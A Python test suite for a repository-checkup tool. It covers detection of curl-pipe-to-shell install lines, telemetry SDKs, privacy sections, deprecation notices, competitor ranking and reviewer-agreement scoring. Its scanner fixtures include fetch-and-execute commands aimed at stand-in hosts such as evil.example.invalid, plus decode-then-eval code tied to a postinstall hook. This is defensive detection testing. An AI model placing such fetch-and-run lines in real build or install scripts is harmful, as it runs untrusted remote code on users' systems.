"""P7 v2：C2 降噪、C3 结构化匹配、C4 隐私段落、D4 维护者声明、A2 v2、盲审评分与 P7 构建器（全部离线，无网络）。"""
import json
import os

from oss_repo_checkup import activity as ACT
from oss_repo_checkup import card as C
from oss_repo_checkup import competitors as CP
from oss_repo_checkup import security as SEC
from oss_repo_checkup.eval import blindreview as BR
from oss_repo_checkup.eval import p7 as P7
from oss_repo_checkup.eval import runner as R
from oss_repo_checkup.eval.__main__ import main as eval_main

U = "https:" + "//"


def _high(files):
    return [(f["rule"], f["path"]) for f in SEC.scan_files(files, list(files))["c2"]["high"]]


def _conf(files, rule="download_exec"):
    return [f["confidence"] for f in SEC.scan_files(files, list(files))["c2"]["findings"] if f["rule"] == rule]


# ---------------- C2 ----------------
def test_c2_official_installer_comment_and_data_pipe():
    assert _conf({"Dockerfile": "FROM x\nRUN curl -fsSL " + U + "deb.nodesource.com/setup_20.x | bash -\n"}) == ["中"]
    assert _conf({"Dockerfile": "FROM x\nRUN curl -fsSL " + U + "evil.example.invalid/setup | bash -\n"}) == ["高"]
    assert _conf({"Dockerfile": "FROM x\nRUN curl -fsSL $URL | bash -\n"}) == ["高"]  # 没有 URL 无法确认是官方地址
    assert _conf({"setup.py": "import os\nos.system('curl " + U + "sh.rustup.rs | sh')\n"}) == ["高"]  # 包安装钩子不降级
    assert _conf({"install.sh": "#!/bin/sh\n# curl " + U + "x.example.invalid | sh\n"}) == ["低"]
    assert _conf({".github/workflows/a.yml": "jobs:\n  a:\n    steps:\n      - run: curl -s " + U + "api.github.com/x | python3 -c 'import json,sys; print(1)'\n"}) == []
    assert _conf({".github/workflows/a.yml": "      - run: curl -s " + U + "x.example.invalid | python3 -c 'exec(input())'\n"}) == ["高"]
    assert _conf({"bin/install.sh": "curl " + U + "astral.sh/uv/install.sh | sh\ncurl " + U + "astral.sh/other | sh\n"}) == ["中", "高"]
    assert SEC.official_installer_line("curl " + U + "foo.sh.rustup.rs/x | sh")
    assert not SEC.official_installer_line("curl " + U + "raw.githubusercontent.com/sample_owner/nvm/x | sh")
    assert SEC.official_installer_line("curl " + U + "raw.githubusercontent.com/nvm-sh/nvm/v0.40.1/install.sh | bash")


def test_c2_generated_bundles_and_lifecycle_refs():
    bundle = "(self.webpackChunk=self.webpackChunk||[]).push([[1],{1:function(e){eval(atob(e))}}]);\n"
    assert SEC.is_generated_js("a/chunk.js", bundle) and not SEC.is_generated_js("a/x.py", bundle) and not SEC.is_generated_js("a/x.js", "")
    assert SEC.is_generated_js("a/min.js", "var a=1;" * 400) and not SEC.is_generated_js("a/n.js", "var a = 1;\n" * 400)
    assert _high({"web/static/chunk.js": bundle}) == []
    assert _conf({"web/chunk.js": bundle + "curl " + U + "x.example.invalid | sh\n"}) == ["低"]
    files = {"package.json": json.dumps({"scripts": {"postinstall": "node ./dist/p.js && node --no-warnings lib/q.mjs"}}), "dist/p.js": bundle}
    assert SEC.lifecycle_script_refs(files) == {"dist/p.js", "lib/q.mjs"}
    assert ("decode_then_exec", "dist/p.js") in _high(files)
    sub = {"pkg/a/package.json": json.dumps({"scripts": {"install": "node s.js"}}), "pkg/b/package.json": "not json", "pkg/c/package.json": json.dumps({"scripts": 1})}
    assert SEC.lifecycle_script_refs(sub) == {"pkg/a/s.js"}
    assert SEC.in_comment_line("x\n  // a", 6) and not SEC.in_comment_line("a = 1", 2)


# ---------------- C3 ----------------
def test_c3_dep_entries_all_manifests():
    E = SEC.dep_entries
    assert ("npm", "@sentry/node", "dev_or_optional") in E("package.json", json.dumps({"devDependencies": {"@sentry/node": "1"}, "dependencies": {"x": "1"}}))
    assert E("package.json", "nope") == [] and E("package.json", "[1]") == []
    assert E("requirements-dev.txt", "rollbar==1\n# c\n-r base.txt\n") == [("pypi", "rollbar", "dev_or_optional")]
    assert E("requirements.txt", "Sentry_SDK[flask]>=1\n") == [("pypi", "sentry-sdk", "runtime")]
    pp = "[project]\ndependencies=['posthog>=1']\n[project.optional-dependencies]\nx=['rollbar']\n[dependency-groups]\ndev=['mixpanel', {include-group='x'}]\n" \
         "[tool.poetry.dependencies]\npython='^3'\nBugsnag='1'\n[tool.poetry.dev-dependencies]\nnewrelic='1'\n[tool.poetry.group.t.dependencies]\nstatsig='1'\n"
    got = set(E("pyproject.toml", pp))
    assert {("pypi", "posthog", "runtime"), ("pypi", "rollbar", "dev_or_optional"), ("pypi", "mixpanel", "dev_or_optional"), ("pypi", "bugsnag", "runtime"),
            ("pypi", "newrelic", "dev_or_optional"), ("pypi", "statsig", "dev_or_optional")} <= got and ("pypi", "python", "runtime") not in got
    assert E("pyproject.toml", "not = = toml") == []
    assert set(E("Pipfile", "[packages]\nsentry-sdk='*'\n[dev-packages]\nrollbar='*'\n")) == {("pypi", "sentry-sdk", "runtime"), ("pypi", "rollbar", "dev_or_optional")}
    sp = "setup(name='x', install_requires=['posthog>=1', 'requests'], extras_require={'e': ['rollbar']})"
    assert {("pypi", "posthog", "runtime"), ("pypi", "rollbar", "dev_or_optional")} <= set(E("setup.py", sp))
    cfg = "[metadata]\nname = x\n[options]\ninstall_requires =\n    sentry-sdk\n[options.extras_require]\nall =\n    rollbar\n"
    assert {("pypi", "sentry-sdk", "runtime"), ("pypi", "rollbar", "dev_or_optional")} <= set(E("setup.cfg", cfg))
    assert E("go.mod", "module x\nrequire (\n\tgithub.com/getsentry/sentry-go v0.1.0\n)\n") == [("go", "github.com/getsentry/sentry-go", "runtime")]
    assert set(E("Cargo.toml", "[dependencies]\nsentry='1'\nx={version='1',optional=true}\n[dev-dependencies]\ny='1'\n")) == {("cargo", "sentry", "runtime"), ("cargo", "x", "dev_or_optional"), ("cargo", "y", "dev_or_optional")}
    assert E("Gemfile", "gem 'rollbar'\ngroup :test do\n  gem 'bugsnag'\nend\n") == [("gem", "rollbar", "runtime"), ("gem", "bugsnag", "dev_or_optional")]
    assert E("pom.xml", "<artifactId>rollbar</artifactId>") == []


def test_c3_structured_imports_and_evidence():
    sd = SEC.load_sdk_list()
    sentry = next(s for s in sd["sdks"] if s["id"] == "sentry")
    assert SEC.code_sdk_hits("a.py", "import sentry_sdk\n", sentry) == {"import"}
    assert SEC.code_sdk_hits("a.py", "# import sentry_sdk\nx = 'sentry_sdk'\n", sentry) == set()
    assert SEC.code_sdk_hits("a.ts", "import * as S from '@sentry/node'\n", sentry) == {"import"}
    assert SEC.code_sdk_hits("a.go", 'import "github.com/getsentry/sentry-go/http"\n', sentry) == {"import"}
    assert SEC.code_sdk_hits("A.java", "import io.sentry.Sentry;\n", sentry) == {"import"}
    assert SEC.code_sdk_hits("a.rb", "require 'sentry-ruby'\n", sentry) == {"import"}
    assert SEC.code_sdk_hits("a.rs", "use sentry::init;\n", sentry) == {"import"}
    assert SEC.code_sdk_hits("a.cs", "using Sentry;\n", sentry) == {"import"}
    assert SEC.code_sdk_hits("a.js", "Sentry.init({})\n", sentry) == {"api_call"}
    ga = next(s for s in sd["sdks"] if s["id"] == "google_analytics")
    assert "script" in SEC.code_sdk_hits("i.html", "<script src='" + U + "www.googletagmanager.com/gtag/js'>", ga)
    otel = SEC.scan_files({"requirements.txt": "opentelemetry-exporter-otlp\n"})["c3"]
    assert otel["n_sdks"] == 1 and not otel["code_evidence"] and not otel["sdks"][0]["counts_as_evidence"]
    plain = SEC.scan_files({"src/i.py": "NAMES = ['rollbar', 'amplitude']\n", "pyproject.toml": "[project]\nkeywords=['mixpanel']\n"})["c3"]
    assert plain["n_sdks"] == 0 and not plain["code_evidence"]
    dsn = SEC.scan_files({"src/s.js": "const dsn = '" + U + "abc@o1.ingest.sentry.io/2'\n"})["c3"]
    assert dsn["code_evidence"] and any(d == "o1.ingest.sentry.io" for d in dsn["telemetry_domains"])
    vend = SEC.scan_files({"src/s.js": "// " + U + "docs.sentry.io/x\nlet u = '" + U + "sentry.io/pricing'\n"})["c3"]
    assert not vend["code_evidence"] and vend["domains_by_category"].get("telemetry_vendor") == 2
    dev = SEC.scan_files({"package.json": json.dumps({"devDependencies": {"@sentry/node": "1"}})})["c3"]
    assert dev["sdks"][0]["via"] == ["dependency_dev_or_optional"] and not dev["code_evidence"]


# ---------------- C4 ----------------
def test_c4_privacy_sections_v2():
    P = SEC.privacy_sections
    assert P("README.md", "# x\n## Privacy\nWe never collect data.\n") == 1
    assert P("docs/privacy.rst", "Privacy Policy\n==============\nWe store nothing.\n") == 1
    assert P("README.md", "# x\n## Privacy\nSee the website.\n") == 0  # 没有数据处理措辞
    assert P("rfcs/0001-telemetry.md", "## Privacy\nwe collect\n") == 0
    assert P("docs/CHANGELOG.md", "## Privacy\nwe collect\n") == 0
    assert P("docs/a.md", "## Privacy middleware design\nstores\n") == 0
    assert P("src/a.py", "# Privacy\ncollect\n") == 0
    r = SEC.scan_files({"rfcs/privacy.md": "x", "src/privacy/x.py": "x=1"}, ["rfcs/privacy.md", "src/privacy/x.py", "PRIVACY.md"])["c4"]
    assert r["privacy_files"] == ["PRIVACY.md"]


# ---------------- D4 ----------------
def test_maintainer_notice_and_status_and_card():
    assert ACT.maintainer_notice("# p\nThis project is no longer maintained.", None, "p")["kind"] == "deprecated"
    assert ACT.maintainer_notice("# p\np has been archived in favour of q", None, "p")["kind"] == "deprecated"
    assert ACT.maintainer_notice("# p\nThe \x60x\x60 option is deprecated.", None, "p") is None
    assert ACT.maintainer_notice("# p\n## Deprecated APIs\n", None, "p") is None
    assert ACT.maintainer_notice("# p\nOnly security fixes will be accepted.", None, "p")["kind"] == "maintenance"
    assert ACT.maintainer_notice(None, "Legacy project, see v2", None)["source"] == "description"
    assert ACT.maintainer_notice(None, None, None) is None
    res = {"archived": False, "level": "active"}
    assert ACT.maintenance_status(res, None)["flag"] is False
    assert ACT.maintenance_status(res, {"kind": "maintenance", "source": "readme", "phrase": "x"})["status"] == "declared_maintenance"
    assert ACT.maintenance_status({"archived": True, "level": "active"}, None)["status"] == "archived"
    assert ACT.maintenance_status({"archived": False, "level": "abandoned"}, None)["flag"]
    act = {"inputs": {"age_days": 3, "archived": False, "git_available": True, "has_issues": False, "release_n": 0, "commits_52w": 9, "active_weeks_52": 5},
           "result": {"level": "active", "total": None, "not_scored": {}, "covered_weight": 0.3, "subscores": {}}, "response": {}, "pulls": {},
           "params": {**ACT.DEFAULT_PARAMS}, "maintenance": {"status": "declared_deprecated", "notice": {"kind": "deprecated", "source": "readme", "phrase": "no longer maintained"}}}
    d4 = next(i for i in C._build_d({"activity": act}, {}) if i.id == "D4")
    assert d4.state == C.WATCH and "no longer maintained" in d4.evidence and "未归档" in d4.evidence


# ---------------- A2 v2 ----------------
META = {"id": 1, "name": "redis", "full_name": "redis/redis", "description": "Redis is an in-memory database key-value store cache", "language": "C",
        "topics": ["redis", "database", "key-value", "cache", "hacktoberfest", "nosql"]}


def test_competitors_v2_queries_exclusions_and_rank():
    assert CP.brand(META) == ("redis", "redis") and CP.brand({"name": "core", "full_name": "home-assistant/core"})[0] == "home-assistant"
    assert CP.category_topics(META) == ["database", "key-value", "cache", "nosql"]
    qs = dict(CP.build_queries_v2(META))
    assert '"alternative to redis" in:readme' in qs["alt_readme"] and qs["category_topic1"].startswith("topic:database") and "redis" not in qs["category_keywords"]
    assert CP.is_derivative(META, {"fork": True}) == "fork"
    assert CP.is_derivative(META, {"name": "awesome-db"}) == "awesome_list"
    assert CP.is_derivative(META, {"name": "redis-py"}) == "name_alike"
    assert CP.is_derivative(META, {"name": "x", "description": "Mirror of the db"}) == "mirror"
    assert CP.is_derivative(META, {"name": "x", "description": "A Go client for Redis"}) == "wrapper_or_tutorial"
    assert CP.is_derivative(META, {"name": "dragonfly", "description": "A modern replacement for Redis"}) is None
    cands = [{"id": 2, "full_name": "demo_peer/dragonfly", "name": "dragonfly", "description": "A modern replacement for Redis and Memcached", "topics": ["database", "cache"], "language": "C++", "stargazers_count": 25000},
             {"id": 3, "full_name": "other_org/redis-clone", "name": "redis-clone", "description": "learning", "topics": [], "language": "C", "stargazers_count": 3},
             {"id": 4, "full_name": "misc_org/bread", "name": "bread", "description": "bread recipes", "topics": [], "language": "Go", "stargazers_count": 1, "via_alt": False}]
    out = CP.rank_v2(META, "in-memory key-value database", cands, {2: "in-memory key-value store, alternative to redis"})
    assert [r["full_name"] for r in out["rows"]] == ["demo_peer/dragonfly", "misc_org/bread"] and out["excluded"] == {"other_org/redis-clone": "name_alike"} and out["rows"][0]["alt"] == 1.0
    assert CP.pre_score_v2(META, cands[0]) > CP.pre_score_v2(META, cands[2])
    assert CP.rank_v2(META, None, [], {})["rows"] == []


class _Resp:
    def __init__(self, status, body):
        self.status, self.body = status, body


class _FakeC:
    stats = {"core_calls": 0, "search_calls": 0}

    def __init__(self, *a, **k):
        self.calls = []

    def refresh_rate(self):
        return {}

    def get(self, url, params=None, **k):
        self.calls.append(url)
        if url.startswith("/search/"):
            if "vs" in params["q"]:
                return _Resp(422, None)
            return _Resp(200, {"items": [{"id": 2, "name": "dragonfly", "full_name": "demo_peer/dragonfly", "description": "replacement for Redis", "topics": ["database"], "stargazers_count": 9},
                                         {"id": 1, "name": "redis", "full_name": "redis/redis"}]})
        if url.endswith("/readme"):
            return _Resp(200, "store")
        if url.endswith("/commits"):
            return _Resp(200, [{"commit": {"committer": {"date": "2020-01-01T00:00:00Z"}}}])
        if "gone" in url:
            return _Resp(404, None)
        if "arch" in url:
            return _Resp(200, {"archived": True})
        return _Resp(200, dict(META, description="Deprecated: use valkey"))


def test_collector_candidates_v2_and_builders(tmp_path, monkeypatch):
    import oss_repo_checkup.client as client_mod
    from oss_repo_checkup.collect import Collector
    col = Collector(_FakeC(), "redis", "redis", {}, log=lambda *a: None)
    cp = col.competitor_candidates_v2(META)
    assert cp["pool_size"] == 1 and cp["per_query"]["vs_readme"] == "HTTP 422" and cp["cands"][0]["via_alt"] and 2 in cp["readmes"]
    monkeypatch.setattr(client_mod, "Client", _FakeC)
    monkeypatch.setenv("GITHUB_TOKEN", "x")
    tp = tmp_path / "t.json"
    tp.write_text(json.dumps({"targets": [{"repo": "redis/redis", "expected": [["Demo_Peer/Dragonfly"], ["no_org/where"]]}, {"repo": "demo_org/gone", "expected": [["sample_owner/b"]]}]}), encoding="utf-8")
    out, top = tmp_path / "o.jsonl", tmp_path / "top.json"
    res = P7.build_competitors_v2(str(tp), str(out), str(top), str(tmp_path / "c"), log=lambda *a: None)
    rows = [json.loads(x) for x in out.read_text(encoding="utf-8").splitlines()]
    assert res["cases"] == 2 and "demo_org/gone" in res["skipped"] and rows[0]["data"]["rank"] == 1 and rows[1]["data"]["in_pool"] is False
    rec = R.make_record("competitor_recall_v2", P7.DS.load_jsonl(str(out)), "t")
    assert rec["confusion"]["tp"] == 1 and rec["extra"]["pool_coverage"] == [1, 2]
    assert eval_main(["build-p7-competitors", "--targets", str(tp), "--out", str(out), "--top", str(top), "--cache", str(tmp_path / "c")]) == 0
    cf = tmp_path / "s.json"
    cf.write_text(json.dumps({"candidates": [{"repo": "demo_org/r", "label": True, "category": "declared"}, {"repo": "demo_org/gone", "label": True, "category": "x"},
                                             {"repo": "demo_org/arch", "label": False, "category": "x"}]}), encoding="utf-8")
    so = tmp_path / "s.jsonl"
    r2 = P7.build_stall_fresh(str(cf), str(so), str(tmp_path / "c"), log=lambda *a: None)
    d = json.loads(so.read_text(encoding="utf-8").splitlines()[0])["data"]
    assert r2["cases"] == 1 and len(r2["skipped"]) == 2 and d["notice_kind"] == "deprecated" and d["v1_flag"] and d["v2_flag"]
    assert eval_main(["build-p7-stall", "--candidates", str(cf), "--out", str(so), "--cache", str(tmp_path / "c")]) == 0


def test_p7_synth_sets_and_repo_cases(tmp_path, monkeypatch):
    assert eval_main(["build-p7-synth", "--dir", str(tmp_path)]) == 0
    for det, f in (("code_pattern_synth", "secpat-synth-v2"), ("telemetry_synth", "telsynth-v2"), ("privacy_synth", "privacy-synth-v2"), ("stalled_not_archived", "stall-synth-v2")):
        rec = R.make_record(det, P7.DS.load_jsonl(str(tmp_path / f"{f}.jsonl")), f)
        assert rec["confusion"]["fp"] == 0, det
    feats = {"a.d1.git": {"c2": {"n_high": 0, "n_medium": 1, "high_rules": [], "medium_rules": ["x"], "n_findings": 1, "by_confidence": {}, "files_scanned": 3},
                          "c3": {"code_evidence": True, "n_sdks": 1, "sdk_ids": ["sentry"], "n_telemetry_domains": 0, "doc_claim": "declares", "mismatch": False, "default_switch": "x"},
                          "c4": {"has_privacy_statement": False, "n_privacy_files": 0, "n_privacy_sections": 0, "storage_kinds": [], "n_device_id_files": 0}},
             "b.d1.git": {"unavailable": "x"}}
    labels = {"a.d1.git": {"id": "n001", "telemetry": "declared", "privacy": False}, "b.d1.git": {"id": "n002", "telemetry": "absent", "privacy": True}}
    assert [len(P7.cases_from_features(feats, labels, w)) for w in ("c2", "c3_declared", "c3_absent", "c4")] == [1, 1, 0, 1]
    monkeypatch.setattr(P7, "scan_dir_features", lambda clones, keys: {})
    lp, fp = tmp_path / "l.json", tmp_path / "f.json"
    lp.write_text(json.dumps(labels), encoding="utf-8")
    fp.write_text(json.dumps(feats), encoding="utf-8")
    assert eval_main(["build-p7-repos", "--clones", str(tmp_path), "--labels", str(lp), "--features", str(fp), "--prefix", str(tmp_path / "x")]) == 0
    assert os.path.exists(str(tmp_path / "x-secrepo.jsonl"))


def test_scan_dir_features_on_real_bare_repo(tmp_path):
    from test_profile import make_repo
    clones = tmp_path / "clones"
    clones.mkdir()
    p = make_repo(tmp_path / "w", {"install.sh": "curl " + U + "x.example.invalid | sh\n", "README.md": "# x\n"})
    os.rename(p, clones / "demo_org__r.d1.git")
    (clones / "demo_org__bad.d1.git").mkdir()
    f = P7.scan_dir_features(str(clones), log=lambda *a: None)
    assert f["demo_org__r.d1.git"]["c2"]["n_high"] == 1 and "unavailable" in f["demo_org__bad.d1.git"]


# ---------------- 盲审评分 ----------------
def test_blind_review_scoring(tmp_path):
    assert BR.cohen_kappa([]) == (None, None, None)
    assert BR.cohen_kappa([(1, 1), (1, 1)])[0] is None
    k, po, _ = BR.cohen_kappa([(1, 1), (0, 0), (1, 0), (0, 0)])
    assert po == 0.75 and k == 0.5
    assert BR.weighted_kappa([]) is None and BR.weighted_kappa([(0, 0), (2, 2), (1, 2)]) > 0.5 and BR.weighted_kappa([(0, 0)]) is None
    key = {"pack_a": [{"item_id": "A-1", "reviewer_a_similar": True, "candidate_created_before_target": True}, {"item_id": "A-2", "reviewer_a_similar": False}, {"item_id": "A-3", "reviewer_a_similar": False}],
           "pack_b": [{"item_id": "B1", "reviewer_a_confidence": "高", "group": "high_alert"}, {"item_id": "B2", "reviewer_a_confidence": "低", "group": "low"}],
           "pack_c": [{"item_id": "C-1", "reviewer_a_c3": {"doc_claim": "declares", "code_evidence": True}, "reviewer_a_c4": {"has_privacy_statement": False},
                       "p5b_manual_telemetry_label": "declared", "p5b_manual_privacy_label": False},
                      {"item_id": "C-2", "reviewer_a_c3": {"doc_claim": "none", "code_evidence": False}, "reviewer_a_c4": {"has_privacy_statement": True}, "p5b_manual_privacy_label": True}]}
    ans = {"notes": "n", "pack_a": [{"item_id": "A-1", "relationship": "复制或再发布"}, {"item_id": "A-2", "relationship": "共同来源或官方关联"}, {"item_id": "A-3", "relationship": "无法判断"}],
           "pack_b": [{"item_id": "B1", "category": "正常的安装或构建写法", "concern": "低"}, {"item_id": "B2", "category": "无法判断", "concern": "无"}],
           "pack_c": [{"item_id": "C-1", "c3_docs_declare_telemetry": "是", "c3_code_telemetry_evidence": "无法判断", "c4_privacy_statement": "否"},
                      {"item_id": "C-2", "c3_docs_declare_telemetry": "否", "c3_code_telemetry_evidence": "否", "c4_privacy_statement": "是"}]}
    a, k_ = tmp_path / "a.json", tmp_path / "k.json"
    a.write_text(json.dumps(ans, ensure_ascii=False), encoding="utf-8")
    k_.write_text(json.dumps(key, ensure_ascii=False), encoding="utf-8")
    res = BR.main_score(str(a), str(k_), str(tmp_path / "s.json"))
    A = res["packs"]["A"]
    assert A["main"]["n_unsure"] == 1 and A["main"]["disagreements"] == ["A-2"] and A["strict"]["disagreements"] == [] and A["eligible_upstream_subset"]["n_items"] == 1
    assert res["packs"]["B"]["alert"]["disagreements"] == ["B1"] and res["packs"]["B"]["ordinal"]["n"] == 2
    assert res["packs"]["C"]["c3_code"]["n_unsure"] == 1 and res["packs"]["C"]["c4_privacy"]["agree"] == 2
    assert "Cohen" in (tmp_path / "s.md").read_text(encoding="utf-8")
    assert eval_main(["score-blind-review", "--answers", str(a), "--key", str(k_), "--out", str(tmp_path / "s2.json")]) == 0
